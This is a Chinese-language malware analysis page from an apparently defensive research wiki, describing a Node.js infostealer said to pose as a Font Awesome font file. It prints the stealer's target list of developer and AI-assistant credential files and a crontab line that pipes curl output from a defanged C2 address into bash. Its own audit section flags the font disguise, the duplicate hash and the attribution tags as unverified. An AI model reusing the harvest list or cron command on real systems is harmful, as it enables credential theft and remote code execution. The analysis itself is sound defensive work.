---
title: "Cross-Platform 2026-12 AI 时代开发者窃密器 NodeStealer fa-solid-400.woff2（伪装字体直偷 .claude/.credentials.json + AWS/NPM/Git + 5 分钟 crontab 实样）"
type: sample-analysis
track: 其他用户行为诱骗
platform: Cross-Platform
family: "NodeStealer-DevBox-ClaudeCreds"
sha256: 81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993
first_seen: "2026-12-05"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\81079ba0fd198c73\\81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993.js"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993.zip"
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
attack_surface: ["developer_credential_theft", "ai_agent_credential_targeting", "unix_crontab_persistence"]
coercion_mechanisms: ["repository_asset_lure_font_disguise_unverified"]
evasion_techniques: ["crontab_ghc2_marker", "curl_pipe_bash_stager", "silent_no_ui_harvest"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: silent_infostealer_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
---
# Cross-Platform 2026-12 AI 时代开发者窃密器 NodeStealer fa-solid-400.woff2（伪装字体直偷 .claude/.credentials.json + AWS/NPM/Git + 5 分钟 crontab 实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993` |
| **归档 SHA-256（MalwareBazaar）** | `81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993` |
| **原始文件名 / 类型** | `fa-solid-400.woff2` / `js`（`1,340` B） |
| **所属赛道 / 平台 / 家族** | `密码框诱导` / `Cross-Platform` / `NodeStealer-DevBox-ClaudeCreds` |
| **首次捕获日期 / 情报标签** | `2026-12-05` / `ContagiousInterview, github, js, NodeStealer, script, US, vscode` |
| **本地解包实样路径** | [81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993.js](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/81079ba0fd198c73/81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993.js) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\81079ba0fd198c73\81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993.js`) |
| **本地原始加密归档路径** | [81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993.zip`) |
| **挂载父页面** | [[[事件] 密码管理器主密码钓鱼（LastPass假维护与遗产继承及1Password告警与KeeLoader）]] |

## 2. 实样深度逆向摘要

2026-12-05 实时捕获的 **全库最具 2026 AI 编程智能体时代前瞻价值的开发者凭据窃密实样——`fa-solid-400.woff2`**（1,340 字节，`NodeStealer`）。攻击者将纯 Node.js 窃密体伪装成前端项目中最司空见惯的 **Font Awesome 图标字体文件 `fa-solid-400.woff2`** 混入开发仓库/依赖包，一旦在开发者本机或 CI/CD `DEVBOX` 被加载，立刻精准收割五大现代研发核心凭据文件——**`.aws/credentials`、`.pypirc`、`.npmrc`、`.git-credentials` 以及 AI 编程助手凭据 `.claude/.credentials.json`**（同时回传 `GITHUB_REPOSITORY` 环境变量），并立即写入每 5 分钟回连的持久化计划任务 **`*/5 * * * * curl -s -m 10 hxxp://193[.]32[.]204[.]199:8080/c2/$(hostname) | bash >/dev/null 2>&1 #ghc2`**！

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`js` / `1,340` 字节
- **提取网络指标（已去活）**：`hxxp://193[.]32[.]204[.]199:8080, hxxp://193[.]32[.]204[.]199:8080/c2/$(hostname`
- 2026 AI 编程代理凭据首例在野实证源码：`var files = [".aws/credentials", ".pypirc", ".npmrc", ".git-credentials", ".claude/.credentials.json"]` + `process.env.GITHUB_REPOSITORY`。
- 字体扩展名伪装 + 5 分钟 crontab 后门：`fa-solid-400.woff2` 实为纯 JS，落地即向 `crontab` 植入 `curl ...:8080/c2/$(hostname) | bash #ghc2`。

## 4. 真实诱导与攻击链还原

以开源/面试前端项目混入伪装成 `fa-solid-400.woff2` 字体的恶意 Node.js 模块 -> 开发者运行构建或测试脚本时静默触发 -> 秒级席卷 AWS/PyPI/NPM/Git 与 Claude AI 编程代理凭据并植入 5 分钟定时远程 Shell 后门。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 针对 `.woff2`/`.png`/`.css` 等静态资源文件实际为 Node.js 脚本且读取 `.claude/.credentials.json`/`.aws/credentials`/`.npmrc` 直接 100% 静态判黑；`HSDR` 对研发工作站 `node` 进程读取多款敏感凭据文件或修改 `crontab` 实施最高级别熔断！

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`silent_infostealer_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 明文 Node.js 脚本可完整字节级解析凭据路径、外传 C2 与 crontab 持久化逻辑，SG 静态层证据充分。
- **落盘二进制精确校验**：`SHA-256 = 81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/81079ba0fd198c73/81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993.js)

**实证复核摘要**：实测为 1,340 B 明文 Node.js 脚本，定向收集 AWS、PyPI、npm、Git、Claude Code 凭据与 SSH 私钥，经 curl POST 外传至 hxxp://193[.]32[.]204[.]199:8080，并写入每 5 分钟拉取 hxxp://193[.]32[.]204[.]199:8080/c2/$(hostname) | bash 的 crontab 持久化。脚本本身无任何密码输入框、网页登录框或银行覆盖层，属后台静默窃密投递，应从密码框诱导主轨重分类至静默窃密子轨。原 MD 的 woff2 字体伪装、归档同哈希及 ContagiousInterview 归因均无法由 ground_truth 佐证，需删除或降级为待证情报。

**本地磁盘实测证据锚点**：
- 1,340 B 明文 Node.js 脚本依次读取 ~/.aws/credentials、~/.pypirc、~/.npmrc、~/.git-credentials、~/.claude/.credentials.json 及 ~/.ssh/id_rsa、~/.ssh/id_ed25519，并截取每文件前 3000 字符。
- 脚本通过 cp.execSync 调用 curl，将拼接结果 POST 至 hxxp://193[.]32[.]204[.]199:8080，超时 15–20 秒。
- 脚本重写 crontab，每 5 分钟执行 curl -s -m 10 hxxp://193[.]32[.]204[.]199:8080/c2/$(hostname) | bash，并以 #ghc2 注释标记。

**自查纠偏记录（较旧版报告修正项）**：
- 标题与表格称原始文件名为 fa-solid-400.woff2、以字体资源伪装投递；ground_truth 仅有哈希命名的 .js（magic 为 var os,），无 woff2 文件头、无原始文件名证据，字体伪装链无法验证。
- MD 将归档 SHA-256 与解包样本 SHA-256 标为同一值，且 local_archive_path 为 .zip 与解包 .js 同哈希不合常理，ground_truth 无归档实体可核。
- ContagiousInterview、github、vscode、US 等情报标签与 2026-12-05 捕获日期均未出现在 ground_truth。
- parent_page 指向 LastPass/1Password 密码管理器钓鱼事件，与本样本的开发者凭据窃取无直接关系，挂接关系缺乏证据。
<!-- CLAUDE_AUDIT_END -->
